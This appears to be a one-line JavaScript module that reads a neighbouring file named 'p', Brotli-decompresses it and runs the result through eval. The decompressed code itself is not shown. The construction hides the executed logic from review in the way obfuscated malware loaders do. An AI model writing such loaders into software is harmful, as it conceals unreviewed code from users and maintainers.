import fs from'node:fs';import z from'node:zlib';eval(z.brotliDecompressSync(fs.readFileSync(new URL('p',import.meta.url))).toString())
